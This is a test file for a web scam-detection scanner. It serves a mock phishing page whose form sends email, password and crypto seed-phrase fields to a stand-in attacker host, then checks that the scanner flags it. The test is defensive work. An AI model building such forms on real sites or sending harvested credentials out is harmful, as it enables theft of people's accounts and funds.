import http from 'node:http';
import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import { scanTarget } from '@/lib/engine/scan';

let server: http.Server;
let port = 0;

beforeAll(async () => {
  server = http.createServer((req, res) => {
    if (req.url === '/steal') {
      res.statusCode = 204;
      res.end();
      return;
    }
    res.setHeader('content-type', 'text/html');
    res.end(`<!doctype html><html lang="en"><head><title>Quick Profit Test</title>
      <meta name="viewport" content="width=device-width"><meta name="robots" content="noindex">
      </head><body><h1>Welcome</h1>
      <p>Double your bitcoin with guaranteed returns 25% daily profit! Account will be suspended, verify your account now!</p>
      <p>You have won a free iphone claim your prize</p>
      <form action="https://collector.evil.example/steal" method="post"><input name="email"><input type="password" name="password"><input name="seed_phrase" placeholder="seed phrase"></form>
      <a href="mailto:someone@gmail.com">mail</a></body></html>`);
  });
  await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve));
  const addr = server.address();
  port = typeof addr === 'object' && addr ? addr.port : 0;
});

afterAll(async () => {
  await new Promise<void>((resolve) => server.close(() => resolve()));
});

describe('scan engine smoke', () => {
  it('produces a low-trust report for a credential-harvesting page', async () => {
    const outcome = await scanTarget(`http://127.0.0.1:${port}/`, {
      allowPrivateForTest: true,
      budgetMs: 6000,
    });
    expect(outcome.ok).toBe(true);
    if (!outcome.ok) return;
    const r = outcome.report;
    const ids = r.signals.map((s) => s.id);
    expect(ids).toContain('content.phrases.multiple');
    expect(ids).toContain('content.forms.seed-phrase');
    expect(ids).toContain('content.forms.off-domain-action');
    expect(ids).toContain('content.quality.noindex');
    expect(ids).toContain('content.quality.thin');
    expect(r.verdict.score).toBeLessThan(40);
    expect(['D', 'E']).toContain(r.verdict.grade);
  }, 20000);

  it('rejects private targets without the test flag', async () => {
    const outcome = await scanTarget('http://127.0.0.1/');
    expect(outcome.ok).toBe(false);
    if (!outcome.ok) expect(outcome.code).toBe('blocked_target');
  });

  it('rejects invalid input gracefully', async () => {
    const outcome = await scanTarget('not a url at all');
    expect(outcome.ok).toBe(false);
    if (!outcome.ok) expect(outcome.code).toBe('invalid_target');
  });

  it('returns a deterministic demo report for demo targets', async () => {
    const outcome = await scanTarget('https://quick-profit-2x.example/', { demo: true });
    expect(outcome.ok).toBe(true);
    if (!outcome.ok) return;
    expect(outcome.report.meta.mode).toBe('demo');
    expect(['D', 'E']).toContain(outcome.report.verdict.grade);
  });
});
